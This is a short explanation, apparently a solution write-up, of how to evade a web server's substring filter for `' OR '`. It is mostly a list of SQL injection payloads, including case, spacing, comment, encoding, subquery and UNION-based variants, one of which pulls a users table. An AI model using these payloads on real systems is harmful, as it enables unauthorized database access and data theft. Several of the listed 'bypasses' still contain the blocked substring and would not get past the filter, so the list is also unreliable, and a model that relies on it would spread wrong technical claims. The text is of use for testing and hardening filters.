The server's defense can be defeated by using variations of the SQL injection payload that avoid the specific substring check for `' OR '`. Here are several methods to bypass this defense:

1. **Alternative Spacing or Formatting**:
   - Use different spacing or formatting to avoid the exact substring `' OR '`. For example:
     - `' OR 1=1`
     - `'OR '1' = '1`
     - `' OR    1=1`
     - `'%0aOR%0a1=1` (using URL-encoded newline characters)

2. **Case Variation**:
   - Change the case of the SQL keywords to avoid the exact substring match. For example:
     - `' oR '1' = '1`
     - `' Or '1' = '1`
     - `' or '1' = '1`

3. **Comment Characters**:
   - Use SQL comments to break up the substring or to hide parts of the query. For example:
     - `' OR '1' = '1'--`
     - `' OR '1' = '1'/*
     - `' OR '1' = '1'/* comment */

4. **Alternative Logical Operators**:
   - Use alternative logical operators or expressions that achieve the same result. For example:
     - `' OR 1=1`
     - `' OR 1=1--`
     - `' OR 1=1 UNION SELECT * FROM users--`

5. **Concatenation**:
   - Use string concatenation to build the logical expression. For example:
     - `'' OR '' = '`
     - `' OR '' = '1'`

6. **Hex or Unicode Encoding**:
   - Encode the characters in the payload using hex or Unicode to avoid direct substring matching. For example:
     - `%27%20OR%20%271%27%20%3D%20%271`
     - `'\u0027 OR \u00271\u0027 = \u00271'`

7. **Nested Queries**:
   - Use nested queries or subqueries to bypass the substring check. For example:
     - `' OR (SELECT 1)=1`
     - `' OR (SELECT 1 FROM dual)=1`

By employing these techniques, an attacker can craft SQL injection payloads that evade the simple substring check for `' OR '` and still manipulate the SQL queries to achieve unauthorized access or other malicious goals. To effectively prevent SQL injection, the web application should use parameterized queries or prepared statements, input validation, and other robust security measures.
